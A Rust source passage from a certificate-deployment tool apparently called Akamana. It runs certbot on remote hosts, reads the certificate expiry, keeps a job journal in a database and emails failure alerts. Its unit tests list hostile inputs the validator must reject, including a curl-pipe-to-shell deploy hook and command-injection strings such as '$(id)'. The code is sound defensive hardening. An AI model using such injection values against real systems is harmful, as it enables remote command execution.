    for d in &domains {
        let _ = write!(cmd, " -d {}", shell_quote(d));
    }
    // Chaque argument supplémentaire est vérifié puis cité : la ligne part
    // dans un shell distant, et ce champ y était recopié tel quel.
    for arg in certbot_extra_args(cfg.extra_args.as_deref())? {
        cmd.push(' ');
        cmd.push_str(&shell_quote(&arg));
    }

    journal(
        state,
        job_id,
        "certbot",
        "running",
        &format!("Running: {cmd}"),
    )
    .await?;
    let (code, out) = exec_command(&handle, &cmd).await?;
    let tail = out
        .chars()
        .rev()
        .take(1500)
        .collect::<String>()
        .chars()
        .rev()
        .collect::<String>();
    if code != 0 {
        return Err(AppError::Remote(format!(
            "certbot exited with status {code}: {tail}"
        )));
    }
    journal(
        state,
        job_id,
        "certbot",
        "ok",
        &format!("certbot succeeded: {tail}"),
    )
    .await?;

    // Best-effort read of the resulting certificate expiry for inventory/monitoring.
    let cert_path = cfg
        .live_cert_path
        .clone()
        .unwrap_or_else(|| format!("/etc/letsencrypt/live/{}/fullchain.pem", domains[0]));
    journal(
        state,
        job_id,
        "read_expiry",
        "running",
        &format!("Reading expiry from {cert_path}"),
    )
    .await?;
    let (ecode, eout) = exec_command(
        &handle,
        &format!(
            "openssl x509 -enddate -noout -in {}",
            shell_quote(&cert_path)
        ),
    )
    .await?;
    let not_after = if ecode == 0 {
        parse_openssl_enddate(&eout)
    } else {
        None
    };
    match not_after {
        Some(dt) => {
            journal(
                state,
                job_id,
                "read_expiry",
                "ok",
                &format!("Certificate valid until {dt} UTC"),
            )
            .await?;
        }
        None => {
            journal(
                state,
                job_id,
                "read_expiry",
                "warn",
                "Could not read certificate expiry",
            )
            .await?;
        }
    }

    journal(state, job_id, "done", "ok", "Certbot run completed").await?;
    Ok(not_after)
}

fn parse_openssl_enddate(output: &str) -> Option<chrono::NaiveDateTime> {
    let line = output.lines().find(|l| l.contains("notAfter="))?;
    let value = line.split("notAfter=").nth(1)?.trim();
    chrono::NaiveDateTime::parse_from_str(value, "%b %e %H:%M:%S %Y GMT").ok()
}

async fn start_certbot_job(
    state: &AppState,
    certbot_config_id: &str,
    actor: &str,
) -> Result<String, AppError> {
    let id = Uuid::new_v4().to_string();
    let now = Utc::now().naive_utc();
    sqlx::query(
        "INSERT INTO deployment_jobs (id, host_application_id, certbot_config_id, trigger_source, status, job_type, started_at, created_by, created_at) \
         VALUES (?, NULL, ?, 'manual', 'running', 'certbot', ?, ?, ?)",
    )
    .bind(&id)
    .bind(certbot_config_id)
    .bind(now)
    .bind(actor)
    .bind(now)
    .execute(&state.pool)
    .await?;
    Ok(id)
}

async fn update_certbot_status(
    state: &AppState,
    certbot_config_id: &str,
    status: &str,
    not_after: Option<chrono::NaiveDateTime>,
) -> Result<(), AppError> {
    sqlx::query(
        "UPDATE certbot_configs SET last_run_status = ?, last_run_at = ?, last_not_after = COALESCE(?, last_not_after), updated_at = ? WHERE id = ?",
    )
    .bind(status)
    .bind(Utc::now().naive_utc())
    .bind(not_after)
    .bind(Utc::now().naive_utc())
    .bind(certbot_config_id)
    .execute(&state.pool)
    .await?;
    Ok(())
}

// ---- Journal / job bookkeeping ----

async fn start_job(
    state: &AppState,
    host_application_id: &str,
    trigger: &str,
    job_type: &str,
    actor: &str,
) -> Result<String, AppError> {
    let tls_key_id: Option<(Option<String>,)> =
        sqlx::query_as("SELECT tls_key_id FROM host_applications WHERE id = ?")
            .bind(host_application_id)
            .fetch_optional(&state.pool)
            .await?;
    let bound_cert = tls_key_id.and_then(|r| r.0);

    let id = Uuid::new_v4().to_string();
    let now = Utc::now().naive_utc();
    sqlx::query(
        "INSERT INTO deployment_jobs (id, host_application_id, tls_key_id, trigger_source, status, job_type, started_at, created_by, created_at) \
         VALUES (?, ?, ?, ?, 'running', ?, ?, ?, ?)",
    )
    .bind(&id)
    .bind(host_application_id)
    .bind(&bound_cert)
    .bind(trigger)
    .bind(job_type)
    .bind(now)
    .bind(actor)
    .bind(now)
    .execute(&state.pool)
    .await?;
    Ok(id)
}

async fn finish_job(state: &AppState, job_id: &str, status: &str) -> Result<(), AppError> {
    sqlx::query("UPDATE deployment_jobs SET status = ?, finished_at = ? WHERE id = ?")
        .bind(status)
        .bind(Utc::now().naive_utc())
        .bind(job_id)
        .execute(&state.pool)
        .await?;
    Ok(())
}

async fn journal(
    state: &AppState,
    job_id: &str,
    step: &str,
    status: &str,
    message: &str,
) -> Result<(), AppError> {
    sqlx::query(
        "INSERT INTO deployment_journal (id, job_id, step, status, message, created_at) VALUES (?, ?, ?, ?, ?, ?)",
    )
    .bind(Uuid::new_v4().to_string())
    .bind(job_id)
    .bind(step)
    .bind(status)
    .bind(message)
    .bind(Utc::now().naive_utc())
    .execute(&state.pool)
    .await?;
    Ok(())
}

async fn update_host_app_status(
    state: &AppState,
    host_application_id: &str,
    status: &str,
) -> Result<(), AppError> {
    sqlx::query(
        "UPDATE host_applications SET last_deploy_status = ?, last_deploy_at = ? WHERE id = ?",
    )
    .bind(status)
    .bind(Utc::now().naive_utc())
    .bind(host_application_id)
    .execute(&state.pool)
    .await?;
    Ok(())
}

async fn send_failure_alert(state: &AppState, host_application_id: &str, error: &str) {
    let Ok(Some(email_to)) = resolve_alert_email(state, host_application_id).await else {
        return;
    };
    let payload = json!({
        "type": "deployment_failure",
        "host_application_id": host_application_id,
        "error": error,
        "timestamp": Utc::now(),
    });
    if let Err(e) =
        crate::notifier::send_email(&email_to, "[Akamana] Deployment failed", &payload).await
    {
        tracing::warn!("failed to send deployment failure alert: {e}");
    }
}

async fn resolve_alert_email(
    state: &AppState,
    host_application_id: &str,
) -> Result<Option<String>, AppError> {
    let row: Option<(Option<String>,)> = sqlx::query_as(
        "SELECT m.alert_email FROM host_applications ha JOIN machines m ON m.id = ha.machine_id WHERE ha.id = ?",
    )
    .bind(host_application_id)
    .fetch_optional(&state.pool)
    .await?;
    if let Some((Some(addr),)) = row {
        if !addr.trim().is_empty() {
            return Ok(Some(addr));
        }
    }
    let default: Option<(String,)> =
        sqlx::query_as("SELECT value_text FROM settings WHERE key_name = 'default_alert_email'")
            .fetch_optional(&state.pool)
            .await?;
    Ok(default.map(|r| r.0).filter(|s| !s.trim().is_empty()))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn certbot_extra_args_accepts_plain_options() {
        let args = certbot_extra_args(Some("--preferred-chain ISRG_Root_X1  --rsa-key-size=4096"));
        assert_eq!(
            args.ok(),
            Some(vec![
                "--preferred-chain".to_string(),
                "ISRG_Root_X1".to_string(),
                "--rsa-key-size=4096".to_string(),
            ])
        );
        assert_eq!(certbot_extra_args(None).ok(), Some(Vec::new()));
    }

    #[test]
    fn certbot_extra_args_refuses_shell_syntax() {
        for hostile in [
            "--deploy-hook 'curl evil|sh'",
            "; id",
            "$(id)",
            "`id`",
            "a&&b",
            "a|b",
            "--x=\"y\"",
            "a>b",
            "a\\b",
        ] {
            assert!(
                certbot_extra_args(Some(hostile)).is_err(),
                "accepted: {hostile}"
            );
        }
    }

    #[test]
    fn certbot_inputs_check_challenge_and_plugin() {
        assert!(validate_certbot_inputs("dns", Some("cloudflare"), None).is_ok());
        assert!(validate_certbot_inputs("webroot", None, Some("--staging")).is_ok());
        // Un greffon vide vaut « pas de greffon ».
        assert!(validate_certbot_inputs("dns", Some(" "), None).is_ok());
        assert!(validate_certbot_inputs("manual", None, None).is_err());
        assert!(validate_certbot_inputs("dns", Some("cloudflare; id"), None).is_err());
        assert!(validate_certbot_inputs("dns", Some("Cloudflare"), None).is_err());
        assert!(validate_certbot_inputs("dns", Some("cloudflare"), Some("$(id)")).is_err());
    }

    #[test]
    fn escalation_defaults_to_direct() {
        assert_eq!(
            resolve_escalation(None, None, false, None),
            Escalation::Direct
        );
    }

    #[test]
    fn application_default_applies_when_target_is_silent() {
        assert_eq!(
            resolve_escalation(None, None, true, None),
            Escalation::Sudo {
                staging_dir: DEFAULT_STAGING_DIR.to_string()
            }
        );
    }

    #[test]
    fn target_can_turn_sudo_off_against_the_application_default() {
        assert_eq!(
            resolve_escalation(Some(false), None, true, Some("/var/tmp/akamana")),
            Escalation::Direct
        );
    }

    #[test]
    fn target_staging_dir_wins_and_blanks_are_ignored() {
        assert_eq!(
            resolve_escalation(Some(true), Some("  "), false, Some("/var/tmp/akamana")),
            Escalation::Sudo {
                staging_dir: "/var/tmp/akamana".to_string()
            }
        );
        assert_eq!(
            resolve_escalation(
                Some(true),
                Some("/home/deploy/tmp"),
                false,
                Some("/var/tmp")
            ),
            Escalation::Sudo {
                staging_dir: "/home/deploy/tmp".to_string()
            }
        );
    }

    #[test]
    fn staged_path_keeps_the_basename_and_isolates_jobs() {
        assert_eq!(
            staged_path("/var/tmp/akamana", "/etc/nginx/certs/site.crt", "job-1"),
            "/var/tmp/akamana/job-1.site.crt"
        );
        // Un répertoire avec barre finale ne doit pas produire un double slash.
        assert_eq!(
            staged_path(".akamana-staging/", "/etc/ssl/private/site.key", "job-2"),
            ".akamana-staging/job-2.site.key"
        );
    }

    #[test]
    fn direct_upload_is_unchanged() {
        assert_eq!(
            upload_command(&Escalation::Direct, "/etc/nginx/site.crt", "644", "job-1"),
            "umask 077; cat > '/etc/nginx/site.crt' && chmod 644 '/etc/nginx/site.crt'"
        );
    }

    #[test]
    fn sudo_upload_stages_installs_and_always_cleans_up() {
        let escalation = Escalation::Sudo {
            staging_dir: "/var/tmp/akamana".to_string(),
        };
        let cmd = upload_command(&escalation, "/etc/ssl/private/site.key", "600", "job-1");
        assert!(cmd.contains("cat > '/var/tmp/akamana/job-1.site.key'"));
        assert!(cmd.contains(
            "sudo -n install -o root -g root -m 600 '/var/tmp/akamana/job-1.site.key' '/etc/ssl/private/site.key'"
        ));
        // Le nettoyage suit un point-virgule, pas un && : il doit avoir lieu même
        // si l'installation échoue, sinon une clé privée reste en clair dans un
        // répertoire non privilégié.
        assert!(cmd.contains("; rc=$?; rm -f '/var/tmp/akamana/job-1.site.key'; exit $rc"));
    }

    #[test]
    fn compound_reload_commands_are_elevated_as_a_whole() {
        let escalation = Escalation::Sudo {
            staging_dir: ".akamana-staging".to_string(),
        };
        assert_eq!(
            privileged_command(&escalation, "nginx -t && systemctl reload nginx"),
            "sudo -n sh -c 'nginx -t && systemctl reload nginx'"
        );
        assert_eq!(
            privileged_command(&Escalation::Direct, "systemctl reload nginx"),
            "systemctl reload nginx"
        );
    }

    #[test]
    fn single_quotes_in_a_reload_command_survive_the_wrapping() {
        let escalation = Escalation::Sudo {
            staging_dir: ".akamana-staging".to_string(),
        };
        assert_eq!(
            privileged_command(&escalation, "echo 'ok'"),
            r"sudo -n sh -c 'echo '\''ok'\'''"
        );
    }
}
